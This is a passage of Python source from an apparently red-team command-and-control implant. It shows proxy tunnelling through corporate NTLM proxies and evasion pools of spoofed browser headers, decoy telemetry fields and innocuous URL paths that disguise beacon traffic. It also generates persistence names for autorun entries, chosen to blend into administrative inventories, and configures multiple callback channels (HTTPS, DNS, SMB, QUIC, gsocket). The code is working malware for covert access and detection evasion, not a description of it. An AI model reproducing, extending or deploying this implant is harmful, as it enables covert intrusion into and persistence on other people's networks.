        """The proxy this build was told to use, if it was told one."""
        routes = []
        relay = self._ntlm_route()
        if relay is not None:
            routes.append(relay)
        endpoint = _proxy_endpoint(self.proxy_url)
        if endpoint is not None:
            routes.append(endpoint)
        return routes

    def _ntlm_route(self) -> Optional[Tuple[str, int]]:
        """The local NTLM relay's address, starting it if it is configured.

        `_NtlmProxyRelay` is a CONNECT proxy on loopback that performs the
        NTLM handshake against the corporate one, so what this class does
        with it is what it does with any proxy: dial it and write a
        CONNECT. That indirection exists because the NTLM exchange has to
        happen on the same TCP connection as the CONNECT it authorises,
        which is not something a caller of this class could arrange.
        """
        cfg = self._proxy_ntlm
        if not cfg.get("enabled"):
            return None
        with self._lock:
            started = self._ntlm_relay
        if started is not None:
            return "127.0.0.1", started.port
        host = str(cfg.get("host") or "").strip()
        username = cfg.get("username") or ""
        password = cfg.get("password") or ""
        if not host or not username or not password:
            logger.warning("tunnel: proxy NTLM is enabled but its host or "
                           "credentials are missing; skipping the relay")
            return None
        try:
            relay = _NtlmProxyRelay(
                host, int(cfg.get("port") or 8080), username, password,
                domain=cfg.get("domain", ""),
                workstation=cfg.get("workstation", ""))
            relay.start()
        except (OSError, RuntimeError) as exc:
            # A local port it could not bind, or no thread to serve it
            # with. Either way the other ways out are still there.
            logger.warning("tunnel: the NTLM proxy relay would not start "
                           "(%s); falling back", exc)
            return None
        with self._lock:
            if self._stop.is_set():
                # `stop` ran while this relay was binding its port, and
                # took `_ntlm_relay` with it. Installing it now would
                # leave a bound loopback port and an accept thread that
                # nothing is left to stop.
                installed = None
            elif self._ntlm_relay is None:
                self._ntlm_relay = relay
                installed = relay
            else:
                # Another thread won the race; one local port is enough.
                installed = self._ntlm_relay
        if installed is not relay:
            relay.stop()
        if installed is None:
            return None
        return "127.0.0.1", installed.port

    def _discovered_routes(self) -> list:
        """What `ProxyDiscovery` finds, run once per endpoint and cached.

        Once, because discovery shells out, reads the registry and makes
        two DNS lookups for WPAD, and a relay that re-ran all of that per
        session would be slow and loud in equal measure. PAC and WPAD
        entries are skipped: their URL is a script to fetch and evaluate,
        not a proxy a CONNECT can be written to.
        """
        with self._lock:
            cached = self._discovered
        if cached is not None:
            return cached
        routes = []
        try:
            for proxy in ProxyDiscovery().discover_all():
                if proxy.get("is_pac"):
                    continue
                endpoint = _proxy_endpoint(proxy.get("url"))
                if endpoint is not None and endpoint not in routes:
                    routes.append(endpoint)
        except Exception as exc:
            # Discovery runs `gsettings`, reads the Windows registry and
            # resolves names. A host where one of those misbehaves still
            # has a direct route to try.
            logger.debug("tunnel: proxy discovery failed: %s", exc)
        with self._lock:
            self._discovered = routes
        return routes

    def _dial_route(self, route: Optional[Tuple[str, int]],
                    port: int) -> socket.socket:
        """One TCP stream by one way out, remembered if it works."""
        if route is None:
            sock = socket.create_connection((self.server, port),
                                            timeout=self.connect_timeout)
        else:
            sock = socket.create_connection(route,
                                            timeout=self.connect_timeout)
            try:
                self._write_connect(sock, port)
            except OSError:
                _shut_socket(sock)
                raise
        with self._lock:
            self._route, self._route_known = route, True
        return sock

    def _write_connect(self, sock: socket.socket, port: int) -> None:
        """`CONNECT <server>:<port>`, and the proxy's answer to it.

        Written here rather than left to urllib because what follows on
        this socket is Noise and not HTTP: urllib would own the stream.
        The target is the tunnel server's single port, which is the whole
        reason there is only one of them -- a second, unpredictable
        destination port is what a default Squid configuration refuses.
        """
        target = "%s:%d" % (self.server, port)
        sock.settimeout(self.connect_timeout)
        sock.sendall(("CONNECT %s HTTP/1.1\r\nHost: %s\r\n"
                      "Proxy-Connection: Keep-Alive\r\n\r\n"
                      % (target, target)).encode("ascii"))
        status = _proxy_read_line(sock)
        for _ in range(_PROXY_MAX_HEADERS):
            if not _proxy_read_line(sock):
                break
        fields = status.split(" ")
        if len(fields) < 2 or fields[1] != "200":
            # 407 lands here as well as 403: this class has no credentials
            # of its own to offer, and the NTLM relay above is the path
            # for a proxy that wants some.
            raise OSError("the proxy answered %r to CONNECT %s"
                          % (status, target))

    # ── bookkeeping ──

    def _handshake(self, sock: socket.socket, payload: bytes) -> NoiseSession:
        """The initiator's two messages, with `payload` inside the first."""
        sock.settimeout(self.connect_timeout)
        noise = NoiseSession.initiator(self._public, self._psk)
        write_frame(sock, noise.initiate(payload))
        noise.complete(read_frame(sock))
        return noise

    def _egress(self) -> Optional[str]:
        with self._lock:
            if not self._route_known:
                return None
            return _route_name(self._route)

    @staticmethod
    def _crypto_path() -> str:
        """Which AES backend this process has: `openssl` or `pure-python`.

        Read through the module rather than copied at construction, so a
        test that forces the slow backend sees it here too.
        """
        return "pure-python" if _USE_PURE_PYTHON_AES else "openssl"

    def _register_socket(self, sock: socket.socket) -> None:
        with self._lock:
            self._relay_sockets.add(sock)

    def _forget_socket(self, sock: socket.socket) -> None:
        with self._lock:
            self._relay_sockets.discard(sock)

    def _count_session(self, delta: int) -> None:
        with self._lock:
            self._sessions += delta
            if delta > 0:
                self._carried += delta


# ── Evasion pools ──

_USER_AGENTS = [
    "Mozilla/5.0 (X11; Linux aarch64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux aarch64; rv:126.0) Gecko/20100101 Firefox/126.0",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36 Edg/122.0.0.0",
    "Mozilla/5.0 (X11; Fedora; Linux x86_64; rv:124.0) Gecko/20100101 Firefox/124.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:126.0) Gecko/20100101 Firefox/126.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36 OPR/107.0.0.0",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
]

_URL_SUFFIXES = [
    "/collect", "/submit", "/sync", "/push", "/update",
    "/report", "/log", "/track", "/event", "/data",
    "/ping", "/health", "/status", "/check", "/query",
]

_ACCEPT_LANGUAGES = [
    "en-US,en;q=0.9",
    "en-GB,en;q=0.9",
    "de-DE,de;q=0.9,en-US;q=0.8,en;q=0.7",
    "fr-FR,fr;q=0.9,en-US;q=0.8",
    "es-ES,es;q=0.9,en;q=0.8",
    "ja-JP,ja;q=0.9,en;q=0.8",
    "zh-CN,zh;q=0.9,en;q=0.8",
    "pt-BR,pt;q=0.9,en;q=0.8",
    "nl-NL,nl;q=0.9,en;q=0.8",
    "it-IT,it;q=0.9,en;q=0.8",
]

_EXTRA_HEADERS = {
    "Sec-Ch-Ua-Platform": ['"Linux"', '"Windows"', '"macOS"'],
    "Sec-Fetch-Dest": ["empty", "document"],
    "Sec-Fetch-Mode": ["cors", "navigate", "no-cors"],
    "Sec-Fetch-Site": ["same-origin", "cross-site"],
    "Cache-Control": ["no-cache", "max-age=0", "no-store"],
    "Pragma": ["no-cache"],
    "DNT": ["1"],
    "X-Requested-With": ["XMLHttpRequest"],
}

# The shortest check-in this beacon will honour. It has existed since the
# initial commit as a bare `max(10, delay)` inside `_jittered_sleep`, and
# the number was applied to the sleep while the configured value went on
# being reported. The server sizes its freshness windows from that report
# -- `online` under `interval * 2`, `stale` under `interval * 5` -- so an
# interval of 2 meant a 4-second online window against a real 10.1-second
# period, and a perfectly healthy beacon flapped between online and
# offline on every single cycle. Measured in the local environment: four
# agents, "Agent Offline" then "Agent Back Online", for ever.
#
# Raising the value instead of hiding it keeps one number true everywhere:
# what the beacon reports is what it waits.
_MIN_INTERVAL = 10
# And a ceiling, because the floor was the only bound. `yaml`'s `.inf`
# and the `sleep` verb's `float("1e400")` both reach this as `inf` -- the
# verb reports it as a success -- and a non-finite interval is not a
# schedule: `int(inf)` raises `OverflowError`, and the way out's
# arithmetic multiplies this number on the beacon thread inside a loop
# with no guard of its own. A year is past every bound this design
# reasons about (its worst case for an outage is a week), so a number
# above it is refused rather than carried into arithmetic that cannot
# hold it.
_MAX_INTERVAL = 31536000


def _interval_note(asked, honoured: float) -> str:
    """Why the interval honoured is not the one asked for, in a clause.

    Said rather than clamped in silence: clamping without saying so is
    what made a healthy beacon look like a failing one for as long as
    this project has existed -- it reported the number it was asked for
    and honoured a different one. The ceiling re-opened that species in
    the same sentence, because both messages named only the floor: an
    operator who asked for thirty days was told the beacon kept a year
    "because the floor is 10s".
    """
    if honoured == asked:
        return ""
    # `asked` is already a number at both call sites -- `float(parts[0])`
    # in `sleep` and `int(...)/1000` in `reconfig` -- so there is no
    # parse to guard here. `NaN` and the infinities are what survive
    # those two: `float("1e400")` is `inf`, not a raise.
    number = float(asked)
    if number != number:
        return (" (asked %r, which is not an interval; %gs was kept)"
                % (asked, honoured))
    if number > _MAX_INTERVAL:
        return (" (asked %gs; the ceiling is %ds, which is a year)"
                % (number, _MAX_INTERVAL))
    return " (asked %gs; the floor is %ds)" % (number, _MIN_INTERVAL)


def _clamp_interval(value) -> float:
    """The interval this beacon will actually honour, from what was asked.

    A value below the floor is raised rather than kept, because the number
    held here is the one reported in every check-in.

    Above the ceiling, and `NaN`, and a yaml integer no float can hold,
    are **not** kept either: this number is multiplied out by the way
    out's arithmetic and by `_jittered_sleep`, and `int(inf)` raises
    where neither has a guard. `float(10 ** 400)` raises `OverflowError`
    rather than returning `inf`, which this did not catch at all.
    """
    try:
        asked = float(value)
    except (TypeError, ValueError, OverflowError):
        return 300.0
    if asked != asked:                              # NaN
        return 300.0
    if asked > _MAX_INTERVAL:
        return float(_MAX_INTERVAL)
    return asked if asked >= _MIN_INTERVAL else float(_MIN_INTERVAL)


_PAYLOAD_FIELDS = [
    "session_token", "auth_hash", "state_key", "nonce", "validation",
    "api_key", "request_token", "cipher_text", "payload_data", "signature",
    "trace_id", "correlation_id", "request_id", "transaction_id",
]


def _decoy_fields(n: int) -> dict:
    """Generate n random telemetry-like decoy fields."""
    pool = {
        "cpu_pct": lambda: round(random.uniform(2, 90), 1),
        "mem_mb": lambda: random.randint(64, 8192),
        "disk_pct": lambda: round(random.uniform(10, 95), 1),
        "request_count": lambda: random.randint(100, 99999),
        "session_count": lambda: random.randint(1, 5000),
        "error_rate": lambda: round(random.uniform(0, 5), 2),
        "latency_ms": lambda: random.randint(1, 500),
        "uptime_hrs": lambda: round(random.uniform(0.1, 720), 1),
        "queue_depth": lambda: random.randint(0, 1000),
        "cache_hit_pct": lambda: round(random.uniform(50, 99.9), 1),
        "gc_pause_ms": lambda: round(random.uniform(0.1, 50), 2),
        "thread_count": lambda: random.randint(4, 128),
        "conn_pool_active": lambda: random.randint(1, 50),
        "batch_size": lambda: random.randint(10, 500),
    }
    keys = random.sample(list(pool.keys()), min(n, len(pool)))
    return {k: pool[k]() for k in keys}


# ── Persistence names ──
#
# One name per build, generated rather than fixed. The HKCU `Run` value
# and the scheduled task used to be one literal written identically in
# every deployment, so a single burned engagement burned the name for
# every deployment that followed it.
#
# Ordinary administrative vocabulary on purpose: the only place this name
# is ever read is an autorun inventory, where the thing that draws an eye
# is a name that belongs to nothing. The trailing hex is what makes two
# builds differ -- two words alone would collide across an engagement.
_PERSIST_WORDS = ("Device", "Display", "Network", "Printer", "Credential",
                  "Policy", "Session", "Storage", "Telemetry", "Update")
_PERSIST_ROLES = ("Host", "Agent", "Broker", "Helper", "Manager", "Service",
                  "Sync", "Worker")


def persistence_name(entropy: bytes) -> str:
    """One build's autorun entry name, derived from `entropy`.

    Two callers, one shape. The generator passes `os.urandom`, so every
    build it issues carries its own name in its config block. `Beacon`
    passes bytes derived from its implant id when a config carries no
    persistence block at all, because that answer has to be the same on
    every run of one artifact on one host -- otherwise an `unpersist`
    would go looking for a name no `persist` ever wrote.

    Four bytes at least. A caller with fewer thought it was passing
    something random and was not, and the name it would get back would be
    the same one every other such caller got.
    """
    if len(entropy) < 4:
        raise ValueError(
            "persistence_name needs at least 4 bytes of entropy, got %d: "
            "fewer than that is not a per-build name" % len(entropy))
    return "%s%s%s" % (_PERSIST_WORDS[entropy[0] % len(_PERSIST_WORDS)],
                       _PERSIST_ROLES[entropy[1] % len(_PERSIST_ROLES)],
                       entropy[2:4].hex())


# ── The gsocket leg's own copies ──
#
# Copied from `software/c2/gsocket/config.py`'s `LEG_DEFAULTS` and from
# `carrier.py`, not imported: this file is served to a target as source
# text and may import only the standard library. `test_gsocket_leg.py`
# compares both copies against their originals, the way
# `test_dns_rescue.py` compares the rescue format's.
#
# `scheme` is "http" and not "https" because `server.py`'s `--ssl` is off
# by default and every shipped `relay_url` is `http://127.0.0.1:8443`.
# Confidentiality on that hop rests on the SRP/AES-256 session gsocket
# negotiates end to end and on the AES-256-GCM envelope inside it.
#
# `max_restarts: 0` means unlimited, the meaning `c2.sliver.max_restarts`
# already has.
_GSOCKET_DEFAULTS = {
    "scheme": "http",
    "local_port": 16443,
    "restart_delay_seconds": 30,
    "max_restarts": 0,
    "ready_timeout_seconds": 20,
}

# How much of the binary to hash at a time, from `carrier._HASH_CHUNK`.
# An implant is a Raspberry Pi Zero, so the digest is streamed rather
# than slurped.
_GSOCKET_HASH_CHUNK = 1024 * 1024

# How long a single readiness probe may take, and how long to wait between
# two of them. Both are about loopback: the forward is on this host or it
# is nowhere, so a connect that has not answered in a second is not going
# to. The ceiling on the whole wait is `ready_timeout_seconds`.
_GSOCKET_PROBE_TIMEOUT = 1.0
_GSOCKET_READY_POLL = 0.25

# What must not reach the child, from `carrier._child_environment`. A deny
# rule and not an allow list, for the reason that module gives: a variable
# withheld from `gs-netcat` produces a carrier that joins the relay
# network and never finds its peer, which is the one failure here nobody
# can diagnose. `RACCOON_` is a prefix rather than a list so that it still
# covers the next credential variable somebody adds; `GSOCKET_ARGS` is
# named because gsocket's own tools append it to the argv this leg built,
# and the shape it could add includes the `-s <secret>` that would put
# this implant's credential in a world-readable `ps` line.
_GSOCKET_ENVIRONMENT_PREFIX_DENIED = "RACCOON_"
_GSOCKET_ENVIRONMENT_DENIED = frozenset({"GSOCKET_ARGS"})


class Beacon:
    """C2 beacon with AES-GCM encryption and network evasion."""

    def __init__(self, config: dict):
        c2 = config["c2"]
        self.interval = _clamp_interval(c2.get("beacon_interval_seconds", 300))
        self.jitter = c2.get("jitter_percent", 20) / 100.0

        https_cfg = c2.get("https", {})
        dns_cfg = c2.get("dns", {})
        smb_cfg = c2.get("smb", {})
        quic_cfg = c2.get("quic", {})
        gsocket_cfg = c2.get("gsocket") or {}

        self.https_enabled = https_cfg.get("enabled", False)
        self.callback_url = https_cfg.get("callback_url", "")
        # `is True`, not truthiness: `bool("false")` is True, and this
        # setting is the difference between a verified channel and one that
        # only says it is. The gsocket block refuses a quoted boolean by
        # name for the same reason; here an unreadable value falls back to
        # the shipped default rather than stopping an implant that is
        # already deployed.
        self.verify_ssl = https_cfg.get("verify_ssl", False) is True
        # Refused rather than ignored when it is not a SHA-256; see
        # `read_pin_sha256`. A beacon with a typo'd pin would otherwise run
        # unpinned while the file says it is pinned.
        self.pin_sha256 = read_pin_sha256(https_cfg.get("pin_sha256"))

        self.dns_enabled = dns_cfg.get("enabled", False)
        self.dns_domain = dns_cfg.get("domain", "")
        self.dns_resolver = dns_cfg.get("resolver", "8.8.8.8")

        self.smb_enabled = smb_cfg.get("enabled", False)
        self.smb_pipe_name = smb_cfg.get("pipe_name", "msrpc_6e2f")
        self.smb_server = smb_cfg.get("server", "")

        self.quic_enabled = quic_cfg.get("enabled", False)
        self.quic_server = quic_cfg.get("server", "")

        # ── the gsocket leg ──
        #
        # Read the way `smb_cfg` and `quic_cfg` are read, with one
        # difference: this leg runs a child process, so two of its
        # settings have to be usable before anything is spawned.
        #
        # There is no validator here and there must not be one.
        # `gsocket/config.validate_leg` is strict, names every offending
        # value, and lives in a module this file may not import; the team
        # server's startup path already calls it. An inline third copy
        # would be the thing that drifts. So a block that is absent,
        # incomplete or unusable reads as **disabled, with the reason
        # logged once** -- which is how the other four transports already
        # behave, except that they do it silently and a leg with a child
        # process can afford to say why.
        #
        # `binary_path` is the deliberate exception: an absent or empty
        # one is left to `_gsocket_binary_problem`, whose copied reason
        # for exactly that case ("binary_path is empty, so there is
        # nothing for the carrier to exec") is better than anything said
        # here, and whose answer reaches the operator as a
        # `binary_missing` rescue record rather than only as a log line
        # on a host nobody can read.
        # `enabled` is read **by value**, never as `bool(...)`: a
        # `bool("false")` is `True`, and YAML does not unquote a quoted
        # scalar, so `enabled: "false"` would have switched this leg on
        # out of a file that says the opposite. "Everything ships
        # disabled" is a constraint of this project, and this is the one
        # leg whose enabled state is an outbound connection to a third
        # party's relay network -- the one direction in which guessing
        # costs something nobody can take back. `config.validate_leg`
        # refuses such a value by name on the team server; here, where a
        # raised exception would cost the whole beacon, anything that is
        # not the boolean `true` is off and says why once.
        raw_enabled = gsocket_cfg.get("enabled", False)
        self.gsocket_enabled = raw_enabled is True
        if "enabled" in gsocket_cfg and not isinstance(raw_enabled, bool):
            logger.warning(
                "The gsocket leg is off: c2.fallback.gsocket.enabled is %r, "
                "and only the boolean true enables this leg -- an unquoted "
                "true or false is what this setting takes", raw_enabled)
        self.gsocket_secret_file = str(gsocket_cfg.get("secret_file") or "")
        self.gsocket_binary_path = str(gsocket_cfg.get("binary_path") or "")
        # Lower-cased here for the same reason `config._checked_sha256`
        # does it: what it is compared against is a `hexdigest()`, and a
        # digest pasted out of a Windows tool would match nothing --
        # which reads as a replaced binary, the one finding in this
        # feature nobody should get wrong.
        self.gsocket_sha256 = str(gsocket_cfg.get("sha256") or "").strip().lower()
        self.gsocket_scheme = _GSOCKET_DEFAULTS["scheme"]
        self.gsocket_local_port = _GSOCKET_DEFAULTS["local_port"]
        self.gsocket_restart_delay_seconds = \
            _GSOCKET_DEFAULTS["restart_delay_seconds"]
        self.gsocket_max_restarts = _GSOCKET_DEFAULTS["max_restarts"]
        self.gsocket_ready_timeout_seconds = \
            _GSOCKET_DEFAULTS["ready_timeout_seconds"]
        unusable = self._gsocket_settings(gsocket_cfg)
        if self.gsocket_enabled and unusable:
            # Once, at construction, and then the leg is off. The leg is
            # not asked again, because the answer cannot change: nothing
            # rereads the config block.
            logger.warning("The gsocket leg is off: %s", unusable)
            self.gsocket_enabled = False

        # The carrier's child, and what this beacon knows about it. All of
        # it is set up here rather than lazily, so that `_gsocket_stop` on
        # a beacon that never started one has something to read.
        self._gsocket_proc: Optional[subprocess.Popen] = None
        # By the monotonic clock: the readiness window and the restart
        # delay are both durations, and a wall-clock step -- NTP catching
        # up on a drop-box that has been off for a month -- would
        # otherwise make one of them negative.
        self._gsocket_started_at: Optional[float] = None
        # Latched once the forward has accepted a connection. It is what
        # makes the second outage free: a carrier that has been up since
        # the first one is not probed again, because the request about to
        # go through it is the probe.
        self._gsocket_ready_seen = False
        # Spawns, not restarts: the first start is one of these, and
        # `max_restarts` is compared against the ones after it.
        self._gsocket_starts = 0
        # Why this leg has stopped trying, and which rescue class says so.
        # Latched, so the reason is logged once and the expensive half of
        # the binary check -- a SHA-256 of a multi-megabyte file -- is
        # paid once rather than on every cycle.
        self._gsocket_problem = ""
        self._gsocket_problem_class = 0

        self._key = decode_key(c2.get("encryption_key"))

        proxy_cfg = c2.get("proxy", {})
        self.proxy_mode = proxy_cfg.get("mode", "auto")
        self.proxy_url = proxy_cfg.get("url", "")
        self._proxy_ntlm_cfg = proxy_cfg.get("ntlm", {})

        self._proxy = ProxyDiscovery(verify=self.verify_ssl)
        self._proxy_session: Optional[_HttpSession] = None
        self._ntlm_relay: Optional[_NtlmProxyRelay] = None

        self._c2_profile = c2.get("c2_profile", {})

        # Validated here rather than at first use: a bad value has to
        # refuse at startup, like every other block in this config.
        self._identity_path = _implant_identity_path(
            c2.get("implant_identity_file"))
        self._implant_id = self._generate_id()
        self._agent_id: Optional[str] = None
        self._running = False
        self._thread: Optional[threading.Thread] = None
        self._registered = False
        self._consecutive_failures = 0
        # Why each leg produced nothing this cycle: transport -> (class,
        # code). Every _beacon_* method already computes this and writes it
        # to a debug log; keeping it is what lets a stuck beacon explain
        # itself over the one channel it has left.
        self._leg_status = {}            # type: Dict[str, Tuple[int, int]]
        self._rescue_flags = 0
        # Armed: set when a rescue goes out, cleared when any leg
        # delivers again. A latch, so there is no rate to detect.
        self._rescue_sent = False
        # Whether that rescue brought back something to do. The team
        # server answering means it is reachable and deciding, which is
        # the decider's reason to stand down -- for the rest of the
        # window, since the rescue is one query per window and the answer
        # it carried is the instruction for all of it. An *empty* answer
        # is not one: the DNS tasking route replies with an encrypted {}
        # even when the queue is empty, on purpose, and "the rescue
        # brought nothing back" is the cycle the decider exists for.
        self._rescue_answered = False

        # ── the way out ──
        #
        # `c2.way_out` is already read: `beacon_config_from_fallback` put
        # `read_way_out_policy`'s answer here, exactly as it puts the
        # decider's. A generated build has no such key, which is this
        # feature's distribution rule rather than an oversight.
        #
        # The scout is a different process -- `raccoon-implant.service`
        # runs `main.py` and this runs under `raccoon-beacon.service` --
        # so the two meet over files under `state_dir`. Everything below is
        # inert while `enabled` is false, which is how this ships, and the
        # directory is emptied with it so that nothing can be written by a
        # reader which forgot to ask.
        #
        # Read **before** the decider's block, because `_egress_usable`
        # consults `_way_out_enabled`: a rule naming a flag only the scout
        # sets can never match on a build with no scout, and that is said
        # when the policy is read rather than on a stuck cycle.
        way_out = c2.get("way_out") or {}
        self._way_out = dict(_WAY_OUT_DEFAULTS)
        self._way_out["model"] = dict(_WAY_OUT_MODEL_DEFAULTS)
        self._way_out.update(way_out)
        self._way_out_enabled = way_out.get("enabled") is True
        self._way_out_state_dir = (self._way_out.get("state_dir") or ""
                                   if self._way_out_enabled else "")
        # The radio rung's leased address, while it holds one: every
        # socket this implant opens is bound to it, which is what makes
        # the rung's `ip rule from <address>` match. Cleared by a
        # rollback, and **not** by a leg delivering -- see
        # `_leg_recovered` for why that was a defect. `_bound_session` is
        # the one place that reads it.
        self._way_out_source = ""
        # Whether **this process** brought the radio up, and the default
        # route this rung's own table held before it took that key. Set
        # here as well as in the verb, because `_radio_rollback_report`
        # reads both and `Beacon.stop()` can reach it on a build where
        # the verb has never run.
        self._radio_raised = False
        self._radio_displaced = ""
        self._radio_route = ""
        # The proxy and headers the implant used on the tapped port,
        # while the radio rung holds a lease. Stashed rather than carried
        # onto the radio -- a proxy on the host's network is not reachable
        # from the radio's -- and put back by a rollback. See
        # `_way_out_bind`.
        self._way_out_tapped_path = None
        # Rung 4's latch, as this process remembers it. Once per
        # deployment, and deliberately **not** reset by `_leg_recovered`:
        # it is the one move here that cannot be undone from the far side,
        # so a second outage does not get a second attempt at it.
        # Re-arming it is a new deployment.
        #
        # The memory is not the latch, though, and that was the defect:
        # this unit carries `Restart=always`, so a flag that started at
        # False re-armed the one move the operator page says in bold can
        # end this implant's connectivity for good, on every restart.
        # `_egress_identity` reads the request file it wrote -- the
        # durable record, the same way `_way_out_publish_state` adopts a
        # window's spent budget rather than refilling it -- and this flag
        # is what still refuses when that write could not be made at all.
        self._way_out_identity_spent = False

        # ── the egress decider ──
        #
        # The policy is already read: `beacon_config_from_fallback` put
        # `read_egress_policy`'s answer here, exactly as it puts
        # `tunnel_config_from_yaml`'s at `c2.tunnel`. A generated build
        # has no such key at all, which is this feature's distribution
        # rule rather than an oversight -- `configs/raccoon.yaml` never
        # reaches a target host, so there is nothing there to read.
        #
        # Nothing re-reads the block. The normalised shape would not
        # survive a second pass -- a refused policy's budget is 0, which
        # the reader refuses by design -- and a second reading would be a
        # second place where a policy is judged.
        policy = c2.get("egress_decider") or {}
        self._egress_enabled = policy.get("enabled") is True
        # Read by value, as the gsocket leg's `enabled` is and for the
        # same reason: this setting is the whole difference between an
        # implant that acts on its own and one that does not, and
        # `bool("false")` is True.
        #
        # `budget` and `rules` only when it is on, which is the reader's
        # contract: the shipped block is disabled *and* carries rules, so
        # taking them regardless would be reading a draft as permission.
        self._egress_budget = 0
        self._egress_rules = []     # type: List[Tuple[int, dict]]
        if self._egress_enabled:
            self._egress_budget = policy.get("budget") or 0
            self._egress_rules = self._egress_usable(policy.get("rules") or [])
        # Consecutive cycles on which no upstream leg delivered, and what
        # this stuck window has spent of its budget. The decider may not
        # act on the first of those cycles -- the operator's decision, and
        # `_egress_act` is where it is kept -- and both of these reset
        # together with the rescue latch when a leg delivers, in
        # `_leg_recovered`.
        self._stuck_cycles = 0
        self._egress_spent = 0

        # The tunnel endpoint runs in its own process, not a thread: the
        # beacon is the access and the tunnel is the convenience, so a
        # hung or crashed tunnel must not be able to take the beacon with
        # it. One child at a time, and the record outlives the child so a
        # check-in can confirm a stop and report a crash.
        self._tunnel_proc: Optional[subprocess.Popen] = None
        self._tunnel_origin = ""
        # Retained so `tunnel start` can refuse before it spawns. The
        # child's own refusal goes to a stderr this process sends to
        # DEVNULL, so without this the operator's whole diagnosis is
        # `exit_code: 1` at the next check-in.
        self._tunnel_cfg = c2.get("tunnel")
        # Why there is no block, when a config file had one this host
        # could not use. `tunnel_mode_problem` cannot tell that case from
        # a build generated without a tunnel, and its answer for the
        # latter -- "generate the build with the tunnel enabled" -- is
        # advice nobody can act on when the tunnel came from
        # `configs/raccoon.yaml`. See `beacon_config_from_fallback`.
        self._tunnel_problem = c2.get("tunnel_problem") or ""
        # `_exec_tunnel` runs on the beacon thread and `stop` on whichever
        # thread owns the process, so the two meet over this.
        self._tunnel_lock = threading.Lock()

        # Persistence: one generated name per build, carried in the config
        # block, so `_exec_persist` and `_exec_unpersist` read one value
        # rather than each holding its own copy of a literal. The name an
        # install wrote is by construction the name a removal looks for.
        persist_cfg = c2.get("persistence") or {}
        # No block means a config file rather than a generated build.
        # Derived from the implant id, which is stable for the life of an
        # **artifact** -- it was "of a host" until the id became an HMAC
        # under the build's own key, and the distinction is the one
        # `persistence_name`'s docstring already drew: the answer has to
        # be the same on every run of *one artifact*, which a config file
        # read twice is. Two configs on one host now get two names, which
        # is what the generator's builds have always done, so the two
        # paths agree instead of the fallback being the odd one. Not from
        # a literal -- a literal here would be the
        # thing this field exists to remove. The id is `_generate_id`'s
        # hex digest, so its own bytes are the entropy: beacon.py's hash
        # call sites are an allow-list in the hardening tests, on purpose,
        # and a name needs no hash of its own.
        self._persist_name = persist_cfg.get("name") or persistence_name(
            bytes.fromhex(self._implant_id[:8]))
        # `path` keeps the payload's path on the autorun command line;
        # `argc` leaves it off and lets the hook in a brought
        # interpreter's own `Lib/` find the payload. Anything else is a
        # build from a newer generator than this artifact, and `path` is
        # the answer that still works without a hook. See
        # `render_sitecustomize` in `software/c2/stagers/startup_hook.py`
        # for why `path` is the default rather than the quieter-looking
        # one.
        gate = persist_cfg.get("gate")
        self._persist_gate = gate if gate in ("path", "argc") else "path"
        self._persist_payload = persist_cfg.get("payload_name") or ""

        # A launcher that runs on the drop-box says so; the Raccoon config on
        # disk is the independent second signal (see _probe_dropbox).
        self._dropbox_hint = bool(c2.get("dropbox", False))
        # Read once: check-ins must not walk sysfs and the routing table.
        self._caps = self._detect_caps()
        # When this process started, for the uptime it reports. Monotonic,
        # so it survives a clock change; see `_get_uptime`.
        self._started = time.monotonic()
        self._uplink_iface = self._detect_uplink_iface()

    # ── Identity ──

    def _persisted_identity(self, path: str) -> Optional[str]:
        """The identity at `path`, minted on first run, or None on failure.

        None rather than an exception on purpose: an implant that cannot
        write its identity must still check in, so the caller falls back
        to the derived id. It is logged either way, because a silent
        fallback is a silent re-registration -- the fleet would gain an
        agent and nobody would know why.
        """
        try:
            with open(path) as handle:
                found = handle.read().strip()
            if len(found) == 16:
                int(found, 16)
                return found
            logger.warning(
                "implant identity at %s is not sixteen hex characters "
                "(%d read); minting a new one, which registers this "
                "implant again", path, len(found))
        except FileNotFoundError:
            pass
        except (OSError, ValueError) as exc:
            logger.warning(
                "implant identity at %s could not be read (%s); minting a "
                "new one, which registers this implant again", path, exc)
        minted = os.urandom(8).hex()
        try:
            directory = os.path.dirname(path)
            if directory:
                os.makedirs(directory, exist_ok=True)
            # Mode before content: a file that exists for a moment at the
            # umask's permissions is a file something else could read.
            handle = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_TRUNC,
                             0o600)
            try:
                os.write(handle, (minted + "\n").encode())
            finally:
                os.close(handle)
            os.chmod(path, 0o600)
        except OSError as exc:
            logger.warning(
                "implant identity could not be written to %s (%s); this "
                "run uses the derived id and the next one will too, so two "
                "copies of this build on this host remain one agent",
                path, exc)
            return None
        return minted

    def _generate_id(self) -> str:
        """This implant's name, under this build's key.

        The inputs are public -- a hostname, an architecture, and the MAC
        of `eth0` where sysfs has one. Hashing them bare, which is what
        this did, made the id **computable by anyone who knows the
        hostname**: on a host with no `/sys/class/net/eth0/address` the
        whole input is two strings a target's own DNS already knows. That
        was half of a *Known limits* entry, and it needed no new state to
        close, because the beacon already holds exactly one secret.

        So the digest is keyed. `hmac.new` under `self._key`, which is
        assigned a dozen lines above this is called: the facts stay the
        same, the output stops being guessable. Sixty-four bits of HMAC
        output over known input reveals nothing about a 256-bit key --
        HMAC-SHA256 is a pseudo-random function -- and that matters
